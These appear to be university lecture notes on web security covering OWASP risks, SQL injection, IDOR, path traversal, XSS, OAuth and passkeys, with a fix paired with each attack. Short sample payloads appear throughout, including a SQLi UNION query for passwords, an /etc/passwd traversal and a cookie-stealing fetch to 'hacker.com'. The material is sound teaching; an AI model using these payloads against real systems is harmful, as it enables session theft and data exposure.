# Lecture 08 - Web Security

## Attack Surface

### Golden Rule of Web Security

- The client is compromised: the browser is entirely under the user's control
- Manipulation: users can modify HTML, bypass JS validation, change HTTP headers, and edit cookies.
- Implication: client side validation (e.g., JS regex for paswords) is for user experience (UI), not security.
Rule: all security validation must happen on the server

### Attack surfaces 

- The server: what the application reads and runs: forms, uploads, URL parameters, headers, cookies; API endpoints nobody links to, objects nobody checks (BOLA), fields nobody meant you to set (mass assignment); and the supply chain.
- The client: what runs in the browser: `innerhtml = location.hash` is DOM XSS in one line; tokens in `localStorage`; a hacked chat widget reads the payment form (Magecart); a key written into the JavaScript is a key everybody has.
- The person: who is asked to decide: phishing and social engineering; the help desk and the reset flow; consent screens.

## OWASP

- __Open web application security project (OWASP)__
- A non profit foundation that works to improve software security
- The OWASP Top 10: A standard awareness document representing the most critical security risks to web applications.
- Community content on attacks and defenses: https://owasp.org/www-community/

- The main problems stay largely the same
    1. Broken Access Control
    2. Security Misconfiguration
    3. Software supply chain failures
    4. Cryptographic failures
    5. Injection
    6. Insecure design
    7. Authentication failures
    8. Software and data integrity failures

## Key vulnerabilities

### Injection (SQL injection /SQLi)

- __scenario__: untrusted data arrives as part of a command.
`query = "SELECT * FROM users" + "WHERE name = '" + userIn + "'";`

- __the attack__: ' OR '1' ='1 closes the string and comments out the rest:
`SELECT * FROM users WHERE name = '' OR '1'='1'`
- __result__: every record
- __or another table (with union)__:
`SELECT name, grade FROM grades WHERE student = 10050 UNION SELECT username, password FROM users`

- __Fixing SQL injection__

- __solution__: parameterised queries.
    - never concatenate input into the SQL string.
    - let the driver bind it: placeholders, not quotes
    - the value arrives as data, never as code.

### Insecure direct object references (IDOR)

- Direct access to an object by user-supplied input, with no authorization check.
- __the attack__: *GET /student/grades?id=10050* is yours; change the ID and *...?id=10051* returns another student's grades.
- __the fix__:
    - check ownership on the server, every time: *if (current_user.id != grade_student_id) return 403;
    - UUIDs raise the cost of enumeration; they do not replace that check.

- Filenames from the user

    - *the client picks a name; the server resolves it.*
    - __Path traversal__ - the name climbs out of the directory:
    - *GET /files?file=../../etc/passwd*
    - __Local file inclusion__ - the name picks the code:
    - *include($_GET['page']);* 
    
    ?page=about.php, or ?page=../uploads/shell.php

    - __Fix for both__: never take a path from the request - resolve it and check it is still inside the root, or have a fixed map of names to files.

### Cross-Site Scripting (XSS)

- __Concept__: the attacker attacks other users, not the database.

- __The mechanism__:
    1. Attacker posts a comment:
    - <script>sendCookiesToAttacker()</script>
    2. Server saves the comment.
    3. When *you* view the page, your browser executes the script.

    - __the fix__: encoding, not ifltering - the defences slide below.

#### XSS variants

- __Reflected XSS__:

- Input is immediately returned in the error message or search result.
- Attack: *site.com/search?q=<script>* ... (sent via email).

- __Attribute injection__:
    - Breaking out of HTML attributes to add event handlers.
    - Code *<img src="user.jpg" alt="USER_INPUT">
    - Input: *" onload="alert(1)*
    - Result: *<img ... alt="" onload="alert(1)">*

### The kill chain: stealing sessions

*How does an alert box lead to account takeover?*

__Goal__: steal the session ID (cookie) or the JWT and be the user. A JWT is *header.payload.signature*: base64url, not encryption - anyone can read it, and a guessable secret can forge it.

1. __Access__: the script reads the sensitive data: *var secret = document.cookie;*

2. __Exfiltration__: the script sends the data to the attacker.
    - *fetch('http://hacker.com/collect?cookie=' + secret);*

3. __Result__: attacker checks their server logs, copies the session ID, and logs in as the victim.

#### XSS defenses

__Context-Aware Encoding (The primary defense)__ 

- Encode special characters before rendering: becomes &lt;, so it is text and not code.
- Most modern frameworks do this automatically.

__HttpOnly Cookies (defense in depth)__

- Flag session cookies *HttpOnly*: JavaScript cannot read *document.cookie*
- If XSS still succeeds the attacker does not get the session ID (but may still act as the user).
- __Content security policy (csp)__
- an HTTP header naming which scripts may run: *Content-Security-Policy: default-src 'self'*.

### Broken authentication

Usually a logic or configuration error, not a code bug.

__Common Mistakes__:

- Weak password policies (Allowing "123456").
- No lockout mechanism (allowing brute force).
- Session IDs in the URL(visible in history/logs).

*What turns a leaked hash table into passwords -- Salt, work factor, a wordlist* - found in lecture 5

- __The fix__:
- Multi factor authentication (MFA).
- Use standard libraries for session management and authentication.
- Don't roll your own crypto

## Authentication beyond passwords

#### Delegated identity OAUTH 2.0 and OIDCS

- __The problem__: every site that keeps its own password store is another place to lose one, and users reuse passwords anyway.
- __the move__: the application never sees the password. An __identity provider__ authenticates the user; the application receives a __token__ instead.
- __OAuth 2.0__ delegates *authorisation*: an access token, limited by __scopes__, lets a client call an API on your behalf.
- __OIDC__ adds the identity layer: a signed __id token__ that says who authenticated.
- __SSO__ (single sign on): one identity provider, many applications that trust it.

### Federated identity: pros and cons

- __Buys__: fewer passwords, one place to revoke access, and __passkeys__ a public key credential bound to the site's origin, so there is nothing to phish.
- __Costs__: the application trusts a third party, and must check the redirect URI, the classic OAuth bug, where a forged callback steals the code.
- __Costs: consent phishing__ - a real login page, asked to grant a real scope to the wrong application.
- __For a person__ - a password manager beats memory; a passkey beats both.

### OAuth: the principles it skipped

*Each is a principle skipped at design time; each fix was bolted on afterwards.*

- __least privilege__: a bearer token *is* authority. *Fix*: sender-constrained tokens.
- __complete mediation__: a *redirect_uri* is believed as sent. *Fix*: eact match, state, PKCE.
- __Fail-safe defaults__: PKCE was optional, and secrets went to clients that cannot keep them. *fix*: both mandatory.
- __Economy of mechanism__: four grants, and each pair of flows brought an attack. Fix: the extras go.

### Passkeys (WebAuthn): No shared secret

- __A key pair per account__: the private key is stored safely (enclave, TPM or password manager); the server keeps only the public key.
- __Enrol and sign in are one ceremony__: the site sends a challenge and itss origin; the device makes a key, or signs the challenge with the key.
- __Nothing is shared__: a stolen user table holds pblic keys - the key signs for the real origin only.

__Pros (vs. Passwords)__: nothing to reuse, guess or phish.

__Problems__: stolen device, account recovery

__Combines with OAuth__: OAuth delegates access, a passkey proves identity.

## Defensive Architecture

### How to build secure apps

- __Defense in depth__: layered security. If the firewall fail, authentication holds. If Auth fails, input validation holds.
- __Least privilege__: the web server should not run as *root*. the DB user should not have *DROP TABLE* rights.
- __Reduce the attack surface__: fewer dependencies, less user input, ...
- __No security by obscurity__: a hidden URL is not a control - *robots.txt*, /.git and /backup are found by anyone who looks.
- __logging and alerting__
- __testing__
- take guidance from the OWASP top 10.

## Tools & Commands

- Using some of these tools on networks you do not own (or permission to test) can be __illegal__.

### Browser Tools

What the browser tells you before you send anything yourself.

- __Browser developer tools (f12)__:
    - *Network tab*: see api requests, headers, and parameters hidden from the UI.
    - *Storage tab*: check for sensitive data in LocalStorage or Cookies.

#### Crafting a request by hand

*The browser's own request, with two things changed: what it asks for, and who it claims to be.

__Start from a real one__: f12 -> Network -> right click -> copy as cURL. Then change one thing and send it:

`curl -i 'http://127.0.0.1:8080/grades?id=10051' \ -H 'Cookie: session =eyJhhh31ht...'`

- -i prints status and headers: a 200 carrying somebody else's data is the whole flag.
- A session cookie is a bearer credential, like the OAuth token - which is why HttpOnly matters and why stealing one needs no password.

#### Automated scanners: what they find, what they miss

- __nmap -script vuln__ - a network scanner's vulnerability scripts: known services, known CVEs.
- __Gobuster / dirb__ - guess paths from a wordlist: */admin, /backup, /.git*; or just fetch *robots.txt*, which lists the paths the owner did not want crawled.
- __Nikto__ - server versions, default files, header trivia.
- __SQLMap__ - automates injection once somebody has found it.

*They find what is known and reachable. They do not find that an ID has no ownership check, or that a signing secret is guessable.

#### Interception Proxies

- __Burp Suite (community edition)__: 
    - Acts as a man in the middle between your browser and the server.
    - Repeater: capture a request, change one parameter, send it, read the reply. Rinse and repeat.

- __OWASP ZAP (zed attack proxy)__: 
    - the open source alt to Burp, offers automated scanning.


## Definitions

## Further Studies
